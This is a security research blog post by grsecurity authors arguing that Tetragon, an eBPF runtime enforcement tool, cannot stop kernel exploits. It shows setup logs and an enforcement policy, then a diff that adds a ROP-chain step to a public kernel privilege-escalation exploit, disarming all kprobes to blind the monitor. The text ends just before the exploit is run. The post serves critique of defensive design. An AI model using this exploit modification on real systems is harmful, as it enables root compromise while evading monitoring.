# Tetragone: A Lesson in Security Fundamentals

By Pawel Wieczorkiewicz & Brad Spengler

May 24, 2022

## Introduction

The story began with a tweet about a new eBPF-based Security Observability and Runtime Enforcement solution, named Tetragon, posted by the CTO of the company (Isovalent) that created it.

![Twitter announcement of Tetragon](https://grsecurity.net/tetragone_images/tetragon_announcement.png)

With a very cute logo, eBPF, Kubernetes, Linux kernel runtime and real-time security enforcer, capable of hooking into all layers of the operating system and application stack, the solution seemed to hit the ground running right from the start. All the features the tool provides can be found at its website: [[1]](#1).

The "transparent security observability across the stack from the lower level up into the applications. File access, networking, storage, syscalls, escalations, function tracers, ..." sounds interesting, but what really caught our eye was the enforcement capabilities.

Going back to security fundamentals, this approach is simply infeasible: post-exploitation detection/mitigation is at the mercy of an exploit writer putting little to no effort into avoiding tripping these detection mechanisms. To help illustrate this point, it helps to think in terms of the graphic below:

![Graphic showing the range of potential for an exploit at different stages](https://grsecurity.net/tetragone_images/exploitation_steps.jpg)

At point 1, a defense employs methods like attack surface reduction to prevent a vulnerability from being reached in the first place. This is highly (even perfectly) effective *where it is possible*. Once a vulnerability can be triggered, however, an attacker will invoke a series of steps in order to achieve both greater reliability and greater control over the vulnerability. The initial steps (points 2 and 3) are precarious and essential: disrupting these either require significant reworking of the exploit or renders it infeasible (due to a high probability of detection), impossible without an additional vulnerability, or simply impossible.

An attacker can use all sorts of evading/bypassing techniques. Some of them might become a standard part of any exploit by default. Let's take a look at the original exploit used in the Tetragon demonstration. By default, it avoids very effectively a handful of popular mitigations:

- W^X - avoids by using ROP
- SMEP - avoids by using ROP
- SMAP - avoids by using data in sprayed kernel-land objects only

At this point, I had a working Tetragon setup, with policies that actually get enforced:

``` shell
wipawel@esx2-ubnt-20-04-02:~/tetragon$ sudo LD_LIBRARY_PATH=$(realpath ./lib) ./tetragon --bpf-lib bpf/objs --btf /home/wipawel/git/tetragon/vmlinux-5.8.0-48-generic --enable-process-cred --enable-process-ns 
[...]
time="2022-05-21T12:37:37+02:00" level=info msg="Loaded BPF maps and events for sensor successfully" sensor=__main__
time="2022-05-21T12:37:37+02:00" level=info msg="Using metadata file" metadata=/home/wipawel/git/tetragon/vmlinux-5.8.0-48-generic
time="2022-05-21T12:37:37+02:00" level=info msg="Loading sensor" name=__main__
time="2022-05-21T12:37:37+02:00" level=info msg="Loading kernel version 5.8.18"
time="2022-05-21T12:37:37+02:00" level=info msg="Loaded BPF maps and events for sensor successfully" sensor=__main__
time="2022-05-21T12:37:37+02:00" level=info msg="Listening for events..."
```

I created a policy that was supposedly similar to the one used in the Tetragon blog post demo (unfortunately, the crucial part was missing from the policy in the Tetragon blog):

``` yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: "capability-protection"
spec:
  kprobes:
  - call: "__x64_sys_execve"
    syscall: true 
    selectors:
    - matchCapabilityChanges:
      - type: Effective
        operator: In
        values:
        - "CAP_SYS_ADMIN"
      matchActions:
      - action: Sigkill
  - call: "do_execve"
    syscall: false
    selectors:
    - matchCapabilityChanges:
      - type: Effective
        operator: In
        values:
        - "CAP_SYS_ADMIN"
      matchActions:
      - action: Sigkill
  - call: "commit_creds"
    syscall: false
    selectors:
    - matchCapabilityChanges:
      - type: Effective
        operator: In
        values:
        - "CAP_SYS_ADMIN"
      matchActions:
      - action: Sigkill
```

and applied it using `tetra`:

``` shell
wipawel@esx2-ubnt-20-04-02:~/tetragon$ ./tetra tracingpolicy add exec.yaml 
time="2022-05-21T12:37:47+02:00" level=info msg="Added generic kprobe sensor: bpf/objs/bpf_generic_kprobe_v53.o -> __x64_sys_execve"
time="2022-05-21T12:37:47+02:00" level=info msg="Added generic kprobe sensor: bpf/objs/bpf_generic_kprobe_v53.o -> do_execve"
time="2022-05-21T12:37:47+02:00" level=info msg="Added generic kprobe sensor: bpf/objs/bpf_generic_kprobe_v53.o -> commit_creds"
time="2022-05-21T12:37:47+02:00" level=info msg="Using metadata file" metadata=/home/wipawel/git/tetragon/vmlinux-5.8.0-48-generic
time="2022-05-21T12:37:47+02:00" level=info msg="Loading sensor" name=__generic_kprobe_sensors__
time="2022-05-21T12:37:47+02:00" level=info msg="Loading kernel version 5.8.18"
time="2022-05-21T12:37:47+02:00" level=info msg="Load probe" Program=bpf/objs/bpf_generic_kprobe_v53.o Type=generic_kprobe
bpf tetragon_kprobe_calls map and progs /sys/fs/bpf/tcpmon/kprobe___x64_sys_execve mapfd 104
time="2022-05-21T12:37:47+02:00" level=info msg="Loaded generic kprobe sensor: bpf/objs/bpf_generic_kprobe_v53.o -> __x64_sys_execve"
time="2022-05-21T12:37:47+02:00" level=info msg="BPF prog was loaded" label=kprobe/generic_kprobe prog=bpf/objs/bpf_generic_kprobe_v53.o
time="2022-05-21T12:37:47+02:00" level=info msg="Load probe" Program=bpf/objs/bpf_generic_kprobe_v53.o Type=generic_kprobe
bpf tetragon_kprobe_calls map and progs /sys/fs/bpf/tcpmon/kprobe_do_execve mapfd 106
time="2022-05-21T12:37:48+02:00" level=info msg="Loaded generic kprobe sensor: bpf/objs/bpf_generic_kprobe_v53.o -> do_execve"
time="2022-05-21T12:37:48+02:00" level=info msg="BPF prog was loaded" label=kprobe/generic_kprobe prog=bpf/objs/bpf_generic_kprobe_v53.o
time="2022-05-21T12:37:48+02:00" level=info msg="Load probe" Program=bpf/objs/bpf_generic_kprobe_v53.o Type=generic_kprobe
bpf tetragon_kprobe_calls map and progs /sys/fs/bpf/tcpmon/kprobe_commit_creds mapfd 108
time="2022-05-21T12:37:48+02:00" level=info msg="Loaded generic kprobe sensor: bpf/objs/bpf_generic_kprobe_v53.o -> commit_creds"
time="2022-05-21T12:37:48+02:00" level=info msg="BPF prog was loaded" label=kprobe/generic_kprobe prog=bpf/objs/bpf_generic_kprobe_v53.o
time="2022-05-21T12:37:48+02:00" level=info msg="Loaded BPF maps and events for sensor successfully" sensor=__generic_kprobe_sensors__
```

Let's take a look at the kernel function attached to the `enabled` file:

``` c
In kernel/kprobes.c:

static ssize_t write_enabled_file_bool(struct file *file,
               const char __user *user_buf, size_t count, loff_t *ppos)
{
        char buf[32];
        size_t buf_size;
        int ret = 0;

        buf_size = min(count, (sizeof(buf)-1));
        if (copy_from_user(buf, user_buf, buf_size))
                return -EFAULT;

        buf[buf_size] = '\0';
        switch (buf[0]) {
        case 'y':
        case 'Y':
        case '1':
                ret = arm_all_kprobes();
                break;
        case 'n':
        case 'N':
        case '0':
                ret = disarm_all_kprobes();
                break;
        default:
                return -EINVAL;
        }

        if (ret)
                return ret;

        return count;
}

static const struct file_operations fops_kp = {
        .read =         read_enabled_file_bool,
        .write =        write_enabled_file_bool,
        .llseek =       default_llseek,
};
```

Now, time to add the `write_enabled_file_bool()` invocation to the ROP chain of theflow's exploit:

``` diff
--- exploit.c    2022-05-21 12:37:05.379811547 +0200
+++ exploit_mod.c    2022-05-21 12:37:01.145040789 +0200
@@ -158,6 +158,9 @@
 // 0xffffffff810005ae : pop rbp ; ret
 #define POP_RBP_RET 0x5AE

+// 0xffffffff810ffb88: pop rdx; pop rbp; ret;
+#define POP_RDX_RBP_RET 0xFFB88
+
 // 0xffffffff81557894 : mov rdi, rax ; jne 0xffffffff81557888 ; xor eax, eax ; ret
 #define MOV_RDI_RAX_JNE_XOR_EAX_EAX_RET 0x557894
 // 0xffffffff810724db : cmp rcx, 4 ; jne 0xffffffff810724c0 ; pop rbp ; ret
@@ -167,6 +170,7 @@
 #define SWITCH_TASK_NAMESPACES 0xC7A50
 #define COMMIT_CREDS 0xC8C80
 #define PREPARE_KERNEL_CRED 0xC9110
+#define WRITE_ENABLED_FILE_BOOL 0x17E050

 #define ANON_PIPE_BUF_OPS 0x1078380
 #define INIT_NSPROXY 0x1663080
@@ -322,6 +326,8 @@
   return 0;
 }

+const char *disable = "n";
+
 // Note: Must not touch offset 0x10-0x18.
 void build_krop(char *buf, uint64_t kbase_addr, uint64_t scratchpad_addr) {
   uint64_t *rop;
@@ -396,6 +402,17 @@
   *rop++ = kbase_addr + MOV_RDI_RAX_JNE_XOR_EAX_EAX_RET;
   *rop++ = kbase_addr + COMMIT_CREDS;

+  *rop++ = kbase_addr + POP_RDI_RET;
+  *rop++ = 0; // RDI
+  *rop++ = kbase_addr + POP_RSI_RET;
+  *rop++ = disable; // RSI
+  *rop++ = kbase_addr + POP_RDX_RBP_RET;
+  *rop++ = 0xDEADBEEF; // RBP
+  *rop++ = 1; // RDX
+  *rop++ = kbase_addr + POP_RCX_RET;
+  *rop++ = 0; // RCX
+  *rop++ = kbase_addr + WRITE_ENABLED_FILE_BOOL;
+
   // switch_task_namespaces(find_task_by_vpid(1), init_nsproxy)
   *rop++ = kbase_addr + POP_RDI_RET;
   *rop++ = 1; // RDI
```

From the Tetragon website [[1]](#1):

![Image of a hasty/inaccurate edit to the Tetragon blog](https://grsecurity.net/tetragone_images/tetragon_wrong_analysis.png)

But, never mind. Let's try the exploit against it:
